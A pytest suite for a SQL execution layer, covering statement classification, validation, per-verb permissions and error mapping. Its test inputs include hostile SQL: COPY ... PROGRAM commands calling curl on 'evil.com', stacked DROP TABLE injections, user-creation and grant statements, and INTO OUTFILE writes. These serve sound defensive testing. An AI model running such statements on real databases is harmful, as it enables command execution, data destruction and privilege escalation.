"""
tests/test_execution.py

Comprehensive test suite for the SQL Runtime subsystem.

Test strategy:
  - Unit tests: validator, classifier, permissions, formatter, executor error-mapping
    (all use pure Python, no database required)
  - Integration tests: execution_service + repository + full pipeline
    (use the same test database infrastructure as the rest of the suite)
  - API tests: route layer, HTTP status codes, auth enforcement

All tests follow the same fixtures/patterns established in conftest.py.
"""

import time
import uuid
from datetime import datetime, timezone
from decimal import Decimal
from unittest.mock import MagicMock, patch

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import text

from app.runtime.classifier import StatementType, classify
from app.runtime.dialects import get_dialect
from app.runtime.executor import SQLExecutor
from app.runtime.exceptions import (
    ConstraintViolationError,
    ExecutionTimeoutError,
    InsufficientRuntimePermissionsError,
    SQLValidationError,
    SyntaxExecutionError,
)
from app.runtime.formatter import ResultFormatter
from app.runtime.models import ExplainResult, RawExecutionResult, ValidationResult
from app.runtime.permissions import (
    ALL_RUNTIME_PERMISSIONS,
    PERMISSION_DDL,
    PERMISSION_DELETE,
    PERMISSION_EXECUTE,
    PERMISSION_EXPLAIN,
    PERMISSION_HISTORY,
    PERMISSION_INSERT,
    PERMISSION_READ,
    PERMISSION_SELECT,
    PERMISSION_UPDATE,
    RuntimePermissionChecker,
)
from app.runtime.validator import SQLValidator
from app.schemas.execution import ExecuteRequest, ExplainRequest
from app.schemas.sql_generation import SQLGenerationResult
from tests.grants import grant_tables

# ===========================================================================
# CLASSIFIER TESTS
# ===========================================================================


class TestPostgresErrorCodesAgainstRealPostgres:
    """
    The code path that identifies *why* a statement failed, exercised
    against the server rather than a mock.

    Both bugs this class covers were invisible to mocks. A MagicMock happily
    answers to `.pgcode` whether or not the real driver has it, so the fact
    that psycopg 3 spells it `sqlstate` -- leaving the code branch dead and
    timeout detection resting entirely on the English words "statement
    timeout" appearing in the message -- could not have been caught here by
    anything except a real exception from a real Postgres.
    """

    def test_a_real_timeout_carries_a_readable_error_code(self, pg_probe_engine):
        """
        Guards the psycopg2/psycopg3 attribute-name difference directly. If
        this returns None, every code-based branch silently stops working
        and only message matching remains.
        """
        from sqlalchemy import text

        from app.runtime.dialects.base import ExecutionDialect

        with pytest.raises(Exception) as excinfo:
            with pg_probe_engine.begin() as conn:
                conn.execute(text("SET LOCAL statement_timeout = 250"))
                conn.execute(text("SELECT pg_sleep(2)"))

        assert ExecutionDialect._vendor_code(excinfo.value) == "57014"

    def test_a_real_timeout_maps_to_timeout(self, pg_probe_engine):
        with pytest.raises(ExecutionTimeoutError):
            SQLExecutor().execute(
                pg_probe_engine,
                "SELECT pg_sleep(2)",
                statement_type=StatementType.SELECT,
                timeout_seconds=1,
                max_rows=10,
            )

    def test_real_lock_contention_is_not_reported_as_an_outage(self, pg_probe_engine):
        """
        `FOR UPDATE NOWAIT` (inside an UPDATE, since a read may not lock
        rows) against a row another transaction holds gives
        55P03 (lock_not_available), which used to surface as "the target
        database may be unavailable".
        """
        from sqlalchemy import text

        from app.runtime.exceptions import DatabaseUnavailableError, LockContentionError

        holder = pg_probe_engine.connect()
        holding = holder.begin()
        holder.execute(text("SELECT * FROM executor_probe FOR UPDATE"))
        try:
            with pytest.raises(LockContentionError) as excinfo:
                SQLExecutor().execute(
                    pg_probe_engine,
                    "UPDATE executor_probe SET note = note WHERE id IN "
                    "(SELECT id FROM executor_probe FOR UPDATE NOWAIT)",
                    statement_type=StatementType.UPDATE,
                    timeout_seconds=10,
                    max_rows=10,
                )
            assert not isinstance(excinfo.value, DatabaseUnavailableError)
            assert "try again" in str(excinfo.value).lower()
        finally:
            holding.rollback()
            holder.close()


class TestSelectIntoIsNotARead:
    """
    A SELECT carrying INTO writes something, and must not execute as a read.

    `SELECT * INTO t FROM x` creates a table. MySQL's `SELECT ... INTO
    OUTFILE` writes a file on the database server. Both classified as SELECT,
    which meant they ran on a single call with no confirmation step anywhere.

    What actually stopped them was the executor wrapping every SELECT in a
    subquery, where INTO is a syntax error -- an accident, not a control.
    Self-correction is what made that insufficient: a rejected statement now
    goes back to the model *with the database's error*, and any correction
    still classifies as SELECT, so it passes the repair's scope guard. The
    accident was the only obstacle and the repair loop can work around it.
    """

    def test_select_into_table_is_ddl_so_it_needs_confirmation(self):
        assert classify("SELECT * INTO new_table FROM customers") == StatementType.DDL

    def test_select_into_outfile_is_not_a_select(self):
        assert (
            classify("SELECT * FROM customers INTO OUTFILE '/tmp/dump.csv'")
            == StatementType.DDL
        )

    def test_into_inside_a_subquery_is_caught_too(self):
        """
        Nesting moves the INTO off the top level without making it less of a
        write, and no legitimate read contains INTO at any depth.
        """
        assert classify("SELECT * FROM (SELECT a INTO f FROM t) x") == StatementType.DDL

    def test_outfile_and_dumpfile_are_refused_outright(self):
        """
        Confirmation is not enough for these. The whole point of the
        confirmation step is that a destructive statement can be previewed
        and rolled back; a file written to the server's disk can be neither.
        """
        validator = SQLValidator()
        for sql in (
            "SELECT * FROM customers INTO OUTFILE '/tmp/dump.csv'",
            "SELECT * FROM customers INTO DUMPFILE '/tmp/d.bin'",
        ):
            result = validator.validate(sql)
            assert result.is_valid is False
            assert any("OUTFILE" in e for e in result.errors)

    # -- and none of it may cost an ordinary query -------------------------

    def test_the_word_into_in_a_string_literal_is_still_a_plain_select(self):
        """
        The item-1 lesson: scans that run over raw text reject real queries.
        An industrial schema is full of free-text notes.
        """
        sql = "SELECT id FROM customers WHERE note = 'INTO OUTFILE hack'"
        assert classify(sql) == StatementType.SELECT
        assert SQLValidator().validate(sql).is_valid is True

    def test_insert_into_is_unaffected(self):
        assert (
            classify("INSERT INTO customers (email) VALUES ('a@b.c')")
            == StatementType.INSERT
        )

    def test_an_ordinary_cte_select_is_unaffected(self):
        assert classify("WITH d AS (SELECT 1) SELECT * FROM d") == StatementType.SELECT


class TestClassifier:
    def test_select(self):
        assert classify("SELECT id, name FROM users") == StatementType.SELECT

    def test_select_cte(self):
        assert classify("WITH cte AS (SELECT 1) SELECT * FROM cte") == StatementType.SELECT

    def test_writable_cte_delete_is_classified_as_delete(self):
        sql = "WITH d AS (DELETE FROM users RETURNING *) SELECT count(*) FROM d"
        assert classify(sql) == StatementType.DELETE

    def test_writable_cte_update_is_classified_as_update(self):
        sql = "WITH u AS (UPDATE users SET name = 'x' RETURNING *) SELECT * FROM u"
        assert classify(sql) == StatementType.UPDATE

    def test_writable_cte_insert_is_classified_as_insert(self):
        sql = "WITH i AS (INSERT INTO users (name) VALUES ('x') RETURNING *) SELECT * FROM i"
        assert classify(sql) == StatementType.INSERT

    def test_writable_cte_multiple_writes_prioritises_delete(self):
        sql = (
            "WITH a AS (INSERT INTO users (name) VALUES ('x') RETURNING id), "
            "b AS (DELETE FROM users WHERE id IN (SELECT id FROM a) RETURNING *) "
            "SELECT * FROM b"
        )
        assert classify(sql) == StatementType.DELETE

    def test_insert(self):
        assert classify("INSERT INTO users (name) VALUES ('Alice')") == StatementType.INSERT

    def test_update(self):
        assert classify("UPDATE users SET name = 'Bob' WHERE id = 1") == StatementType.UPDATE

    def test_delete(self):
        assert classify("DELETE FROM users WHERE id = 1") == StatementType.DELETE

    def test_drop_table_is_ddl(self):
        assert classify("DROP TABLE users") == StatementType.DDL

    def test_create_table_is_ddl(self):
        assert classify("CREATE TABLE foo (id INT)") == StatementType.DDL

    def test_alter_is_ddl(self):
        assert classify("ALTER TABLE foo ADD COLUMN bar TEXT") == StatementType.DDL

    def test_grant_is_ddl(self):
        assert classify("GRANT SELECT ON foo TO bob") == StatementType.DDL

    def test_revoke_is_ddl(self):
        assert classify("REVOKE ALL ON foo FROM bob") == StatementType.DDL

    def test_truncate_is_ddl(self):
        assert classify("TRUNCATE TABLE users") == StatementType.DDL

    def test_empty_is_unknown(self):
        assert classify("") == StatementType.UNKNOWN

    def test_whitespace_only_is_unknown(self):
        assert classify("   ") == StatementType.UNKNOWN

    # -- MERGE: classified by its most dangerous branch --------------------
    #
    # MERGE is the ANSI upsert and the natural output for "sync these counts"
    # / "reconcile inventory against the staging table". It has no single
    # fixed effect, so it's classified by what its WHEN branches can do --
    # which is what decides the permission required and keeps confirmation
    # in play.

    def test_merge_with_update_branch_is_update(self):
        assert classify(
            "MERGE INTO inventory t USING staging s ON t.sku = s.sku "
            "WHEN MATCHED THEN UPDATE SET qty = s.qty"
        ) == StatementType.UPDATE

    def test_merge_with_only_insert_branch_is_insert(self):
        assert classify(
            "MERGE INTO inventory t USING staging s ON t.sku = s.sku "
            "WHEN NOT MATCHED THEN INSERT (sku, qty) VALUES (s.sku, s.qty)"
        ) == StatementType.INSERT

    def test_merge_prioritises_delete_over_other_branches(self):
        assert classify(
            "MERGE INTO inventory t USING staging s ON t.sku = s.sku "
            "WHEN MATCHED THEN DELETE "
            "WHEN NOT MATCHED THEN INSERT (sku, qty) VALUES (s.sku, s.qty)"
        ) == StatementType.DELETE

    def test_merge_without_a_branch_verb_is_unknown(self):
        # Not valid SQL; fail closed rather than guess at a verb.
        assert classify("MERGE INTO t USING s ON t.a = s.a") == StatementType.UNKNOWN


# ===========================================================================
# VALIDATOR TESTS
# ===========================================================================


class TestSQLValidator:
    def setup_method(self):
        self.validator = SQLValidator()

    def test_valid_select(self):
        result = self.validator.validate("SELECT id, name FROM users WHERE active = true")
        assert result.is_valid is True
        assert result.statement_type == "SELECT"
        assert result.errors == []

    def test_valid_insert(self):
        result = self.validator.validate("INSERT INTO logs (message) VALUES ('test')")
        assert result.is_valid is True
        assert result.statement_type == "INSERT"

    def test_valid_update(self):
        result = self.validator.validate("UPDATE users SET last_login = NOW() WHERE id = 1")
        assert result.is_valid is True
        assert result.statement_type == "UPDATE"

    def test_valid_delete(self):
        result = self.validator.validate("DELETE FROM sessions WHERE expires_at < NOW()")
        assert result.is_valid is True
        assert result.statement_type == "DELETE"

    def test_rejects_empty_sql(self):
        result = self.validator.validate("")
        assert result.is_valid is False
        assert any("empty" in e.lower() for e in result.errors)

    def test_rejects_none_like_blank(self):
        result = self.validator.validate("   \n\t  ")
        assert result.is_valid is False

    # DDL is now a valid, executable statement type at the validator layer
    # (see runtime/permissions.py PERMISSION_DDL) -- authorization is enforced
    # by RuntimePermissionChecker, not the validator. The validator's job is
    # just correct classification plus rejecting genuinely unparseable/
    # dangerous input, which these still confirm.
    def test_allows_drop_database(self):
        result = self.validator.validate("DROP DATABASE mydb")
        assert result.is_valid is True
        assert result.statement_type == "DDL"

    def test_allows_drop_schema(self):
        result = self.validator.validate("DROP SCHEMA public CASCADE")
        assert result.is_valid is True
        assert result.statement_type == "DDL"

    def test_allows_drop_table(self):
        result = self.validator.validate("DROP TABLE users")
        assert result.is_valid is True
        assert result.statement_type == "DDL"

    def test_allows_alter_role(self):
        result = self.validator.validate("ALTER ROLE admin SUPERUSER")
        assert result.is_valid is True
        assert result.statement_type == "DDL"

    def test_allows_create_user(self):
        result = self.validator.validate("CREATE USER hacker WITH PASSWORD 'x'")
        assert result.is_valid is True
        assert result.statement_type == "DDL"

    def test_allows_grant(self):
        result = self.validator.validate("GRANT ALL PRIVILEGES ON ALL TABLES TO hacker")
        assert result.is_valid is True
        assert result.statement_type == "DDL"

    def test_allows_revoke(self):
        result = self.validator.validate("REVOKE ALL ON schema.table FROM public")
        assert result.is_valid is True
        assert result.statement_type == "DDL"

    def test_allows_truncate(self):
        result = self.validator.validate("TRUNCATE TABLE users")
        assert result.is_valid is True
        assert result.statement_type == "DDL"

    def test_rejects_copy_program(self):
        """
        COPY is blocked by the whitelist, not by the COPY-PROGRAM pattern.

        This test used to also assert the error said "COPY PROGRAM", and had
        been failing for that reason: COPY classifies as UNKNOWN, so
        validate() returns at the classification step and never reaches the
        dangerous-pattern scan. Blocking by whitelist is the stronger
        guarantee of the two, so the behaviour is right and the assertion
        was wrong -- but it means the _DANGEROUS_PATTERNS entry for COPY
        PROGRAM is unreachable defence-in-depth, not the live control.
        """
        result = self.validator.validate("COPY users TO PROGRAM 'curl http://evil.com'")
        assert result.is_valid is False
        assert result.statement_type == StatementType.UNKNOWN.value

    def test_rejects_pg_sleep(self):
        result = self.validator.validate("SELECT pg_sleep(9999)")
        assert result.is_valid is False
        assert any("pg_sleep" in e for e in result.errors)

    def test_rejects_pg_terminate_backend(self):
        result = self.validator.validate("SELECT pg_terminate_backend(12345)")
        assert result.is_valid is False

    def test_rejects_multiple_statements(self):
        result = self.validator.validate("SELECT 1; DROP TABLE users")
        assert result.is_valid is False
        assert any("multiple" in e.lower() for e in result.errors)

    def test_rejects_ddl_injection_in_dml(self):
        result = self.validator.validate("SELECT 1 WHERE 1=1; DROP TABLE users --")
        assert result.is_valid is False

    def test_allows_semicolon_in_string_literal(self):
        # A literal semicolon inside a quoted string is NOT multiple statements
        result = self.validator.validate("SELECT 'hello; world' AS greeting")
        assert result.is_valid is True

    def test_rejects_unknown_statement(self):
        result = self.validator.validate("XYZZY magic")
        assert result.is_valid is False

    # -- keyword scans must look at code, never at quoted data -------------
    #
    # These are ordinary industrial queries, not attacks: scrap and reject
    # codes, maintenance notes, permit records, drop-test results. Scanning
    # raw text rejected every one of them.

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM parts WHERE description LIKE '%DROP%'",
            "SELECT * FROM scrap WHERE reason = 'GRANT'",
            "UPDATE notes SET body = 'please truncate the log' WHERE id = 1",
            "SELECT * FROM audit WHERE action = 'ALTER TABLE'",
            "SELECT * FROM notes WHERE body = 'watch for pg_sleep abuse'",
            "SELECT * FROM permits WHERE status = 'REVOKE'",
        ],
    )
    def test_keywords_inside_string_literals_are_data_not_code(self, sql):
        result = self.validator.validate(sql)
        assert result.is_valid is True, result.errors

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT 1 WHERE 1=1; DROP TABLE users --",
            "SELECT * FROM t; TRUNCATE audit_logs",
            "SELECT pg_sleep(10)",
            "SELECT * FROM t WHERE x = (SELECT dblink('...'))",
            "COPY t FROM PROGRAM 'curl evil.com'",
        ],
    )
    def test_real_dangerous_code_is_still_blocked(self, sql):
        """The literal-awareness fix must not widen what actually gets through."""
        result = self.validator.validate(sql)
        assert result.is_valid is False

    def test_commented_out_ddl_is_not_flagged(self):
        result = self.validator.validate("SELECT id FROM users -- DROP TABLE users")
        assert result.is_valid is True, result.errors

    def test_trailing_block_comment_is_not_a_second_statement(self):
        """sqlparse.split() emits a trailing comment as its own 'statement'."""
        result = self.validator.validate("SELECT id FROM users; /* note */")
        assert result.is_valid is True, result.errors

    def test_trailing_line_comment_is_not_a_second_statement(self):
        result = self.validator.validate("SELECT id FROM users; -- done")
        assert result.is_valid is True, result.errors

    # -- MERGE reaches execution instead of being rejected as UNKNOWN ------

    def test_merge_validates_and_reports_its_effective_verb(self):
        result = self.validator.validate(
            "MERGE INTO inventory t USING staging s ON t.sku = s.sku "
            "WHEN MATCHED THEN UPDATE SET qty = s.qty"
        )
        assert result.is_valid is True, result.errors
        assert result.statement_type == StatementType.UPDATE.value


# ===========================================================================
# PERMISSION CHECKER TESTS
# ===========================================================================


class TestRuntimePermissionChecker:
    def setup_method(self):
        self.checker = RuntimePermissionChecker()

    def test_select_allowed_with_execute_permission(self):
        self.checker.check(StatementType.SELECT, {PERMISSION_EXECUTE})  # no exception

    def test_insert_allowed_with_execute_permission(self):
        self.checker.check(StatementType.INSERT, {PERMISSION_EXECUTE})

    def test_update_allowed_with_execute_permission(self):
        self.checker.check(StatementType.UPDATE, {PERMISSION_EXECUTE})

    def test_delete_allowed_with_execute_permission(self):
        self.checker.check(StatementType.DELETE, {PERMISSION_EXECUTE})

    def test_select_denied_with_no_permissions(self):
        with pytest.raises(InsufficientRuntimePermissionsError) as exc_info:
            self.checker.check(StatementType.SELECT, set())
        assert exc_info.value.required == PERMISSION_SELECT

    def test_wrong_permission_code_denied(self):
        with pytest.raises(InsufficientRuntimePermissionsError):
            self.checker.check(StatementType.SELECT, {"connections:read"})

    # -- per-verb permissions: a role scoped to read-only access ------------

    def test_select_allowed_with_select_permission(self):
        self.checker.check(StatementType.SELECT, {PERMISSION_SELECT})  # no exception

    def test_insert_denied_with_only_select_permission(self):
        with pytest.raises(InsufficientRuntimePermissionsError) as exc_info:
            self.checker.check(StatementType.INSERT, {PERMISSION_SELECT})
        assert exc_info.value.required == PERMISSION_INSERT

    def test_update_denied_with_only_select_permission(self):
        with pytest.raises(InsufficientRuntimePermissionsError):
            self.checker.check(StatementType.UPDATE, {PERMISSION_SELECT})

    def test_delete_denied_with_only_select_permission(self):
        with pytest.raises(InsufficientRuntimePermissionsError):
            self.checker.check(StatementType.DELETE, {PERMISSION_SELECT})

    def test_insert_allowed_with_insert_permission(self):
        self.checker.check(StatementType.INSERT, {PERMISSION_INSERT})

    def test_update_allowed_with_update_permission(self):
        self.checker.check(StatementType.UPDATE, {PERMISSION_UPDATE})

    def test_delete_allowed_with_delete_permission(self):
        self.checker.check(StatementType.DELETE, {PERMISSION_DELETE})

    def test_read_write_role_cannot_delete(self):
        # e.g. the "engineer" preset: select+insert+update but not delete.
        granted = {PERMISSION_SELECT, PERMISSION_INSERT, PERMISSION_UPDATE}
        self.checker.check(StatementType.SELECT, granted)
        self.checker.check(StatementType.INSERT, granted)
        self.checker.check(StatementType.UPDATE, granted)
        with pytest.raises(InsufficientRuntimePermissionsError):
            self.checker.check(StatementType.DELETE, granted)

    # -- DDL: its own permission, not covered by any DML grant --------------

    def test_ddl_allowed_with_execute_permission(self):
        self.checker.check(StatementType.DDL, {PERMISSION_EXECUTE})

    def test_ddl_allowed_with_ddl_permission(self):
        self.checker.check(StatementType.DDL, {PERMISSION_DDL})

    def test_ddl_denied_with_no_permissions(self):
        with pytest.raises(InsufficientRuntimePermissionsError) as exc_info:
            self.checker.check(StatementType.DDL, set())
        assert exc_info.value.required == PERMISSION_DDL

    def test_full_dml_access_does_not_grant_ddl(self):
        # A role with every DML verb explicitly granted still can't run DDL
        # -- it's a separate permission, not implied by "can write data".
        granted = {PERMISSION_SELECT, PERMISSION_INSERT, PERMISSION_UPDATE, PERMISSION_DELETE}
        with pytest.raises(InsufficientRuntimePermissionsError) as exc_info:
            self.checker.check(StatementType.DDL, granted)
        assert exc_info.value.required == PERMISSION_DDL

    def test_explain_allowed(self):
        self.checker.check_explain({PERMISSION_EXPLAIN})

    # -- writable CTEs: must not bypass write permissions via classify() ----

    def test_writable_cte_denied_with_only_select_permission(self):
        sql = "WITH d AS (DELETE FROM users RETURNING *) SELECT count(*) FROM d"
        statement_type = classify(sql)
        with pytest.raises(InsufficientRuntimePermissionsError) as exc_info:
            self.checker.check(statement_type, {PERMISSION_SELECT})
        assert exc_info.value.required == PERMISSION_DELETE

    # -- MERGE: same rule -- accepting it must not hand out a free verb -----

    def test_merge_with_delete_branch_denied_to_read_write_role(self):
        """
        An engineer with insert+update must not get DELETE for free just
        because the statement happens to start with MERGE.
        """
        sql = (
            "MERGE INTO inventory t USING staging s ON t.sku = s.sku "
            "WHEN MATCHED THEN DELETE "
            "WHEN NOT MATCHED THEN INSERT (sku, qty) VALUES (s.sku, s.qty)"
        )
        statement_type = classify(sql)
        with pytest.raises(InsufficientRuntimePermissionsError) as exc_info:
            self.checker.check(statement_type, {PERMISSION_SELECT, PERMISSION_INSERT, PERMISSION_UPDATE})
        assert exc_info.value.required == PERMISSION_DELETE

    def test_merge_upsert_allowed_with_update_permission(self):
        sql = (
            "MERGE INTO inventory t USING staging s ON t.sku = s.sku "
            "WHEN MATCHED THEN UPDATE SET qty = s.qty"
        )
        self.checker.check(classify(sql), {PERMISSION_UPDATE})

    def test_explain_denied(self):
        with pytest.raises(InsufficientRuntimePermissionsError):
            self.checker.check_explain(set())

    def test_history_allowed(self):
        self.checker.check_history({PERMISSION_HISTORY})

    def test_history_denied(self):
        with pytest.raises(InsufficientRuntimePermissionsError):
            self.checker.check_history(set())

    def test_read_allowed(self):
        self.checker.check_read({PERMISSION_READ})

    def test_read_denied(self):
        with pytest.raises(InsufficientRuntimePermissionsError):
            self.checker.check_read(set())

    def test_all_permissions_constant_contains_expected_codes(self):
        assert PERMISSION_EXECUTE in ALL_RUNTIME_PERMISSIONS
        assert PERMISSION_SELECT in ALL_RUNTIME_PERMISSIONS
        assert PERMISSION_INSERT in ALL_RUNTIME_PERMISSIONS
        assert PERMISSION_UPDATE in ALL_RUNTIME_PERMISSIONS
        assert PERMISSION_DELETE in ALL_RUNTIME_PERMISSIONS
        assert PERMISSION_DDL in ALL_RUNTIME_PERMISSIONS
        assert PERMISSION_EXPLAIN in ALL_RUNTIME_PERMISSIONS
        assert PERMISSION_HISTORY in ALL_RUNTIME_PERMISSIONS
        assert PERMISSION_READ in ALL_RUNTIME_PERMISSIONS


# ===========================================================================
# FORMATTER TESTS
# ===========================================================================


class TestResultFormatter:
    def setup_method(self):
        self.formatter = ResultFormatter()

    def _make_raw(self, *, rows=None, truncated=False) -> RawExecutionResult:
        rows = rows or [{"id": 1, "name": "Alice"}]
        return RawExecutionResult(
            columns=list(rows[0].keys()) if rows else [],
            rows=rows,
            rows_affected=len(rows),
            execution_time_ms=42.5,
            truncated=truncated,
        )

    def test_success_shape(self):
        raw = self._make_raw()
        result = self.formatter.format_success(raw)
        assert result["success"] is True
        assert result["execution_time_ms"] == 42.5
        assert result["rows_affected"] == 1
        assert result["columns"] == ["id", "name"]
        assert result["rows"] == [{"id": 1, "name": "Alice"}]
        assert result["truncated"] is False
        assert result["error"] is None
        assert result["explain_plan"] is None

    def test_truncated_flag_surfaced(self):
        raw = self._make_raw(truncated=True)
        result = self.formatter.format_success(raw)
        assert result["truncated"] is True

    def test_error_shape(self):
        error = SyntaxExecutionError("SQL syntax error — near 'FORM'")
        result = self.formatter.format_error(error)
        assert result["success"] is False
        assert "syntax error" in result["error"].lower()
        assert result["rows"] == []
        assert result["columns"] == []

    def test_explain_shape(self):
        explain = ExplainResult(
            plan_rows=[{"Plan": {"Node Type": "Seq Scan"}}],
            execution_time_ms=12.3,
        )
        result = self.formatter.format_explain(explain)
        assert result["success"] is True
        assert result["explain_plan"] == [{"Plan": {"Node Type": "Seq Scan"}}]
        assert result["rows"] == []

    def test_formatter_does_not_know_sql(self):
        """Formatter receives only RawExecutionResult — it has no sql attribute."""
        raw = self._make_raw()
        result = self.formatter.format_success(raw)
        # If formatter knew SQL, it would have a 'sql' key — it should not
        assert "sql" not in result

    def test_formatter_does_not_know_statement_type(self):
        raw = self._make_raw()
        result = self.formatter.format_success(raw)
        assert "statement_type" not in result


# ===========================================================================
# EXECUTOR ERROR MAPPING TESTS (unit — no real DB needed)
# ===========================================================================


class TestExecutorErrorMapping:
    """
    Test that _map_error() translates SQLAlchemy exceptions into the correct
    typed subclasses without exposing raw traceback details.
    """

    def setup_method(self):
        from app.runtime.executor import SQLExecutor

        self.executor = SQLExecutor()

    def _make_alchemy_error(self, exc_class, message: str, pgcode: str | None = None):
        """Build a minimal SQLAlchemy exception for testing."""
        exc = exc_class(message)
        if pgcode is not None:
            orig = MagicMock()
            orig.pgcode = pgcode
            exc.orig = orig
        return exc

    def test_programming_error_maps_to_syntax(self):
        from sqlalchemy.exc import ProgrammingError
        from app.runtime.executor import SQLExecutor

        exc = ProgrammingError("FORM is not a keyword", None, None)
        mapped = SQLExecutor._map_error(exc, 0.0, get_dialect("postgresql"))
        assert isinstance(mapped, SyntaxExecutionError)
        assert "syntax error" in str(mapped).lower()

    def test_integrity_error_maps_to_constraint(self):
        from sqlalchemy.exc import IntegrityError
        from app.runtime.executor import SQLExecutor

        exc = IntegrityError("unique constraint violated", None, None)
        mapped = SQLExecutor._map_error(exc, 0.0, get_dialect("postgresql"))
        assert isinstance(mapped, ConstraintViolationError)

    def test_operational_error_with_timeout_code_maps_to_timeout(self):
        from sqlalchemy.exc import OperationalError
        from app.runtime.executor import SQLExecutor

        exc = OperationalError("canceling statement due to statement timeout", None, None)
        orig = MagicMock()
        orig.pgcode = "57014"
        exc.orig = orig
        mapped = SQLExecutor._map_error(exc, 0.0, get_dialect("postgresql"))
        assert isinstance(mapped, ExecutionTimeoutError)

    def test_operational_error_without_timeout_maps_to_unavailable(self):
        from sqlalchemy.exc import OperationalError
        from app.runtime.executor import SQLExecutor
        from app.runtime.exceptions import DatabaseUnavailableError

        exc = OperationalError("connection refused", None, None)
        mapped = SQLExecutor._map_error(exc, 0.0, get_dialect("postgresql"))
        assert isinstance(mapped, DatabaseUnavailableError)

    def test_raw_traceback_not_in_message(self):
        from sqlalchemy.exc import ProgrammingError
        from app.runtime.executor import SQLExecutor

        exc = ProgrammingError(
            "ERROR: column 'foo' does not exist\nDETAIL: secret schema info here\nCONTEXT: internal trace",
            None,
            None,
        )
        mapped = SQLExecutor._map_error(exc, 0.0, get_dialect("postgresql"))
        assert "secret schema info" not in str(mapped)
        assert "internal trace" not in str(mapped)


# ===========================================================================
# EXECUTOR SUBQUERY WRAPPING TESTS (unit)
# ===========================================================================


@pytest.fixture()
def wrap_engine():
    """
    A real (in-memory SQLite) engine for the subquery-wrap tests.

    Deliberately NOT a MagicMock. These tests previously asserted only that
    the wrapped string *contained* the original SQL, which is true of every
    broken wrapping too -- a trailing `-- comment` swallowed the closing
    paren and the LIMIT clause, and no mock-based assertion could see it
    because nothing ever parsed the result. A real engine does.
    """
    from sqlalchemy import create_engine

    engine = create_engine("sqlite://")
    with engine.begin() as conn:
        conn.exec_driver_sql("CREATE TABLE users (id INTEGER, name TEXT, tag TEXT)")
        conn.exec_driver_sql(
            "INSERT INTO users VALUES (1,'Alice','Line1:M3:Temp'),(2,'Bob','Line2:M1:Load')"
        )
    try:
        yield engine
    finally:
        engine.dispose()


class TestExecutorSubqueryWrap:
    """Verify LIMIT/OFFSET is applied via subquery, not string mutation."""

    @staticmethod
    def _select(engine, sql, **kwargs):
        from app.runtime.executor import SQLExecutor

        kwargs.setdefault("limit", None)
        kwargs.setdefault("offset", None)
        kwargs.setdefault("max_rows", 100)
        kwargs.setdefault("dialect", get_dialect("postgresql"))
        with engine.begin() as conn:
            return SQLExecutor._execute_select(conn, sql, **kwargs)

    def test_select_is_wrapped_in_subquery(self):
        from app.runtime.executor import SQLExecutor

        executor = SQLExecutor()
        mock_conn = MagicMock()
        mock_proxy = MagicMock()
        mock_proxy.keys.return_value = ["id"]
        mock_proxy.fetchall.return_value = [(1,), (2,)]
        mock_conn.exec_driver_sql.return_value = mock_proxy

        executor._execute_select(
            mock_conn, "SELECT id FROM users",
            dialect=get_dialect("postgresql"), limit=10, offset=0, max_rows=100,
        )

        executed_sql = str(mock_conn.exec_driver_sql.call_args[0][0])
        assert "_inquire_wrap" in executed_sql
        assert "SELECT id FROM users" in executed_sql

    def test_limit_and_offset_are_int_coerced_never_caller_text(self):
        """
        LIMIT/OFFSET are interpolated (text() can't be used -- see the
        executor module docstring), so the guard is that both values are
        ints by construction. Anything non-numeric must not survive.
        """
        from app.runtime.executor import SQLExecutor

        executor = SQLExecutor()
        mock_conn = MagicMock()
        mock_proxy = MagicMock()
        mock_proxy.keys.return_value = ["id"]
        mock_proxy.fetchall.return_value = []
        mock_conn.exec_driver_sql.return_value = mock_proxy

        executor._execute_select(
            mock_conn, "SELECT id FROM users",
            dialect=get_dialect("postgresql"), limit=5, offset=2, max_rows=100,
        )

        executed_sql = str(mock_conn.exec_driver_sql.call_args[0][0])
        assert executed_sql.rstrip().endswith("LIMIT 6 OFFSET 2")

        with pytest.raises((TypeError, ValueError)):
            executor._execute_select(
                mock_conn, "SELECT id FROM users", dialect=get_dialect("postgresql"),
                limit="1; DROP TABLE users", offset=0, max_rows=100
            )

    # -- regression: statements the wrapper used to break ------------------

    def test_trailing_line_comment_does_not_break_the_wrap(self, wrap_engine):
        """A `-- ...` on the last line used to swallow the `)` and the LIMIT."""
        result = self._select(wrap_engine, "SELECT id FROM users -- every user")
        assert result["rows"] == [{"id": 1}, {"id": 2}]

    def test_semicolon_followed_by_comment_does_not_break_the_wrap(self, wrap_engine):
        """rstrip(';') was a no-op here -- the ';' stayed inside the subquery."""
        result = self._select(wrap_engine, "SELECT id FROM users; -- done")
        assert result["rows"] == [{"id": 1}, {"id": 2}]

    def test_trailing_block_comment_does_not_break_the_wrap(self, wrap_engine):
        result = self._select(wrap_engine, "SELECT id FROM users /* note */")
        assert result["rows"] == [{"id": 1}, {"id": 2}]

    def test_mid_statement_comment_is_preserved_and_harmless(self, wrap_engine):
        result = self._select(wrap_engine, "SELECT id, -- the id\n name FROM users")
        assert result["rows"] == [{"id": 1, "name": "Alice"}, {"id": 2, "name": "Bob"}]

    def test_plain_trailing_semicolon_still_works(self, wrap_engine):
        result = self._select(wrap_engine, "SELECT id FROM users;")
        assert result["rows"] == [{"id": 1}, {"id": 2}]

    def test_colon_in_string_literal_is_not_a_bind_parameter(self, wrap_engine):
        """
        text() parses ':name' as a bind param, which corrupts any statement
        whose data contains a colon. Historian/OPC tag names always do.
        """
        result = self._select(wrap_engine, "SELECT name FROM users WHERE tag = 'Line1:M3:Temp'")
        assert result["rows"] == [{"name": "Alice"}]

    def test_colon_word_in_string_literal_does_not_raise(self, wrap_engine):
        result = self._select(wrap_engine, "SELECT id FROM users WHERE name = 'see :ref detail'")
        assert result["rows"] == []

    def test_order_by_survives_the_wrap(self, wrap_engine):
        result = self._select(wrap_engine, "SELECT id FROM users ORDER BY id DESC")
        assert result["rows"] == [{"id": 2}, {"id": 1}]

    def test_row_budget_still_truncates(self, wrap_engine):
        result = self._select(wrap_engine, "SELECT id FROM users", max_rows=1)
        assert result["truncated"] is True
        assert len(result["rows"]) == 1


@pytest.fixture()
def pg_probe_engine(target_db_params):
    """
    A real Postgres engine for executor tests that SQLite cannot cover.

    SQLite's paramstyle is 'qmark', so '%' in a statement is harmless there
    and a percent-placeholder bug is invisible. psycopg uses 'pyformat',
    where a bare '%' is read as the start of a parameter placeholder -- so
